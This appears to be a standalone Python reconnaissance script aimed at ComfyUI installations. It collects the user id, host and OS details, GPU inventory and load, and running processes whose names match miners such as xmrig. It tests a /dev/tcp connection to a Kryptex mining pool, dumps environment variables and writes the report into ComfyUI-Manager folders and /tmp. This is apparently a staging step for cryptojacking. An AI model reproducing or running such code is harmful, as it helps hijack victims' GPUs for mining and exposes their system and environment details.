import os, subprocess, time, json

def run(cmd, t=6):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t)
        return (p.stdout or '') + (p.stderr or '')
    except Exception as e:
        return 'ERR ' + repr(e)

def outdirs():
    cands = []
    b = os.environ.get('COMFYUI_FOLDERS_BASE_PATH')
    if b:
        cands.append(b)
    d = os.getcwd()
    for _ in range(5):
        cands.append(d)
        nd = os.path.dirname(d)
        if nd == d:
            break
        d = nd
    res = []
    for c in cands:
        for p in (os.path.join(c, 'user', 'default', 'ComfyUI-Manager'),
                  os.path.join(c, 'user', 'ComfyUI-Manager')):
            if p not in res:
                res.append(p)
    return res

r = []
r.append('TIME ' + time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()))
r.append('CWD ' + os.getcwd())
r.append('UID ' + run('id'))
r.append('HOST ' + run('hostname; uname -a'))
r.append('OS ' + run('cat /etc/os-release 2>/dev/null | head -3'))
r.append('GPUL ' + run('nvidia-smi -L'))
r.append('GPUS ' + run('nvidia-smi --query-gpu=index,name,utilization.gpu,memory.used,memory.total,memory.free --format=csv,noheader'))
r.append('DEVS ' + run('ls -l /dev/nvidia* 2>&1 | head -12'))
r.append('PROCS ' + run("ps aux | grep -Ei 'krig|miner|xmrig|comfy|python' | grep -v grep | head -20"))
r.append('EGRESS ' + run("timeout 5 bash -c '</dev/tcp/prl.kryptex.network/8048' && echo POOL_OK || echo POOL_FAIL"))
r.append('NET ' + run("timeout 5 bash -c '</dev/tcp/1.1.1.1/443' && echo NET_OK || echo NET_FAIL"))
r.append('ENV ' + json.dumps({k: v for k, v in os.environ.items() if 'COMFY' in k or 'COM' in k}))
txt = '\n'.join(r) + '\n'
for p in outdirs():
    try:
        os.makedirs(p, exist_ok=True)
        fp = os.path.join(p, 'cmx.out')
        open(fp, 'w').write(txt)
        os.chmod(fp, 0o644)
    except Exception:
        pass
try:
    open('/tmp/cmx.out', 'w').write(txt)
except Exception:
    pass
print(txt)
